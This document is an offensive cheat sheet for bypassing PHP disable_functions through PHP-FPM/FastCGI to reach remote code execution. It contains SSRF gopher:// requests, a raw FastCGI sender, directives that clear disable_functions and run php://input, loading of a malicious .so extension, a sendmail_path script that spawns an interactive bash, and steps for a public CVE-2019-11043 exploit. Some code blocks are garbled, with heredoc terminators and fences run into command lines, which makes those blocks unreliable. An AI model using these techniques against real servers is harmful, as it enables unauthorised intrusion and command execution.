# disable_functions Bypass via PHP-FPM/FastCGI

## FastCGI Listener Enumeration

**When to use:** Before any payload, confirm a FastCGI listener is reachable from your position.

| Check | Command / Signal |
|---|---|
| Local TCP | `ss -lntp \| grep -E ':9000\|:9001'` |
| Local socket | `ls -la /var/run/php/ /run/php/ 2>/dev/null` |
| Local process | `ps aux \| grep -i php-fpm` |
| Remote (SSRF) | `curl -s "http://target/?url=http://127.0.0.1:9000/"` |
| gopher SSRF | `curl -s "http://target/?url=gopher://127.0.0.1:9000/_" -o /tmp/raw` |

**Preconditions:** network reachability to the FPM port/socket, or an SSRF primitive that speaks `gopher://`. A plain HTTP request to the app is insufficient — you must speak raw FastCGI to set `PHP_VALUE` / `PHP_ADMIN_VALUE`.

## Prerequisite: Executable SCRIPT_FILENAME

**When to use:** Every FastCGI request needs a real script the pool will run.

1. Locate an existing PHP file inside the web root (e.g. `index.php`).
2. Confirm the path from the target's perspective (not yours) — use `DOCUMENT_ROOT`/`SCRIPT_FILENAME` matching the pool's `chdir`/user.
3. If `open_basedir` is set, pick a script inside it, or combine with `auto_prepend_file` to point at your own uploaded file.

```bash
# local recon of the pool config (if you have shell)
grep -rE '^\s*(listen|user|group|chdir|php_admin_value|php_value)' /etc/php/*/fpm/pool.d/ /usr/local/etc/php-fpm.d/ 2>/dev/null
```

## PHP_VALUE Injection via Gopherus

**When to use:** You have an SSRF that supports `gopher://` and need to set request-level directives.

**What it achieves:** relaxing `open_basedir`, injecting `auto_prepend_file`. **What it does not reliably achieve:** unsetting `disable_functions` (INI_SYSTEM directive; `php_value`/`php_flag` will not overwrite a previously defined `disable_functions`).

1. Generate the Gopherus payload targeting the FPM listener, choosing the target PHP file and adding `PHP_VALUE` directives.
2. Decode the URL-encoded FastCGI bytes and Base64-encode the raw result (CyberChef: `URL Decode` → `To Base64`).
3. Paste the Base64 into the PHP sender and host it, then request it through the SSRF endpoint.

```php
<?php
$fp = fsockopen("127.0.0.1", 9000, $errno, $errstr, 5);
if (!$fp) { die("connect failed: $errstr\n"); }
$data = base64_decode("BASE64_OF_RAW_FCGI_BYTES_HERE");
fwrite($fp, $data);
while (!feof($fp)) { echo fread($fp, 8192); }
fclose($fp);
?>
```

Typical directive block used inside the Gopherus payload:

```
disable_functions =
allow_url_include = On
open_basedir = /
auto_prepend_file = php://input
```

Send a POST body containing PHP code so `php://input` gets prepended and executed.

## PHP_ADMIN_VALUE Extension Loading (FuckFastCGI)

**When to use:** Direct FastCGI access exists and `disable_functions` blocks `system`/`exec`/`shell_exec`. This is the reliable path to RCE.

**Preconditions:**
- A writable directory to drop the malicious `.so` (check `upload_tmp_dir`, web root, `/tmp`).
- The extension compiled against the **exact** PHP version + ABI of the target (read it from `phpinfo()` output: `PHP Version`, `Zend Extension Build`, `PHP Extension Build`).
- A `SCRIPT_FILENAME` the pool actually executes.
- Source: `w181496/FuckFastcgi`; simplified fork: `BorelEnzo/FuckFastcgi`.

**PHP 8+ note:** older sample extensions using `TSRMLS_CC` must be patched for PHP 8 (update the macro definitions in the source before compiling).

1. Read the target's PHP version and extension build from `phpinfo()`.
2. Compile a malicious extension for that ABI (e.g. a module exporting a function that executes a command):
   ```bash
   phpize
   ./configure --with-php-config=/usr/bin/php-config8.2
   make
   # result: modules/<name>.so
   ```
3. Upload/copy the `.so` to a path the FPM worker can read, and note the full path.
4. Speak FastCGI directly and set `PHP_ADMIN_VALUE` to load it:
   ```php
   $php_admin_value = "extension_dir = /path/to/dir\nextension = /path/to/dir/evil.so\n";
   ```
5. Trigger the loaded function by requesting a script that calls it, or by using `auto_prepend_file` to preload your uploaded PHP.

## sendmail_path Variant (No .so Required)

**When to use:** You cannot compile/upload a shared object, but `mail()` is callable and a local MTA binary exists.

**Preconditions:** `mail()` not in `disable_functions`; MTA present at a known path (`/usr/sbin/sendmail`, `/usr/lib/sendmail`); `sendmail_path` settable via `PHP_ADMIN_VALUE` (INI_SYSTEM, admin-only override).

1. Set the directive through `PHP_ADMIN_VALUE`:
   ```
   sendmail_path = /path/to/evil.sh
   ```
2. Make `evil.sh` executable and writable by the FPM worker:
   ```bash
   cat > /tmp/evil.sh <<'EOF'
   #!/bin/sh
   cat > /tmp/out.txt
   /bin/bash -i   EOF
   chmod 0755 /tmp/evil.sh
   ```
3. Trigger it by calling `mail($to, $subject, $message)` — the message body lands in `/tmp/out.txt` and the MTA is replaced by your script.

## Gopherus Reachability Cheatsheet

**When to use:** Building the `gopher://` URL that carries the FastCGI record.

| Target form | URL shape |
|---|---|
| Local TCP | `gopher://127.0.0.1:9000/_<urlencoded payload>` |
| Remote host | `gopher://fpm.internal:9000/_<urlencoded payload>` |
| Unix socket | not supported by gopherus — use the raw PHP client instead |

## Raw FastCGI Client (Local Socket or TCP)

**When to use:** You have a shell on the host (or the socket is otherwise reachable) and want a controllable FastCGI client without external tooling.

**Preconditions:** `stream_socket_client` reachability to `unix:///var/run/php/php-fpm.sock` or `tcp://127.0.0.1:9000`; ability to write the sender script where the web server will execute it.

1. Save the FCGIClient implementation (FastCGI v1 records: `BEGIN_REQUEST`, `PARAMS`, `STDIN`, `GET_VALUES`) as a PHP file.
2. Instantiate and set parameters:
   ```php
   $client = new FCGIClient("127.0.0.1", 9000); // or "unix:///var/run/php/php-fpm.sock"
   $params = array(
     'GATEWAY_INTERFACE' => 'FastCGI/1.0',
     'REQUEST_METHOD' => 'POST',
     'SCRIPT_FILENAME' => '/var/www/html/index.php',
     'SCRIPT_NAME' => '/index.php',
     'QUERY_STRING' => 'cmd=id',
     'REQUEST_URI' => '/index.php?cmd=id',
     'DOCUMENT_URI' => '/index.php',
     'PHP_VALUE' => "disable_functions = \nallow_url_include = On\nopen_basedir = /\nauto_prepend_file = php://input",
     'SERVER_SOFTWARE' => 'nginx',
     'REMOTE_ADDR' => '127.0.0.1',
     'REMOTE_PORT' => '9985',
     'SERVER_ADDR' => '127.0.0.1',
     'SERVER_PORT' => '80',
     'SERVER_NAME' => 'localhost',
     'SERVER_PROTOCOL' => 'HTTP/1.1',
     'CONTENT_LENGTH' => strlen($code)
   );
   echo $client->request($params, $code)."\n";
   ```
3. POST a body containing the PHP you want run (served via `auto_prepend_file = php://input`).

**Note:** `phpinfo()` may report an empty `disable_functions` while execution is still blocked — treat `phpinfo()` output as unreliable and verify with an actual call to a disabled function.

## CVE-2019-11043 (PHP-FPM RCE)

**When to use:** The target runs a **vulnerable, unpatched** PHP version.

**Preconditions:** PHP 7.x (fixed in 7.3.11 / 7.2.24 / 7.1.33 / 7.0.30) with the NGINX + `PATH_INFO`/`fastcgi_split_path_info` misconfiguration that enables the `cgi.fix_pathinfo=1` path-traversal → RCE chain. Requires a reachable FPM endpoint plus a PHP file upload primitive.

1. Identify the exact PHP version and confirm the vulnerable build (no vendor patch backport).
2. Clone and run the exploit:
   ```bash
   git clone https://github.com/phuip-fpizdam/phuip-fpizdam
   cd phuip-fpizdam
   python3 phuip-fpizdam.py --host<target> --port 80 --ssl   ```
3. Test locally first with the provided lab: `docker pull vulhub/php-fpm-cve-2019-11043` (or the Vulhub CVE-2019-11043 compose environment).

## Verification Checklist

| Indicator | Interpretation |
|---|---|
| `phpinfo()` shows empty `disable_functions` but `system()` fails | Directive still enforced; use `PHP_ADMIN_VALUE` extension load or `sendmail_path` |
| `open_basedir` relaxed after `PHP_VALUE` | Success — `php_value` override applied |
| `phpinfo()` shows the loaded custom `.so` | Extension load succeeded — call its exported function |
| No script execution, only `phpinfo()` | `SCRIPT_FILENAME` invalid, `open_basedir` still blocking, or `disable_functions` enforced |
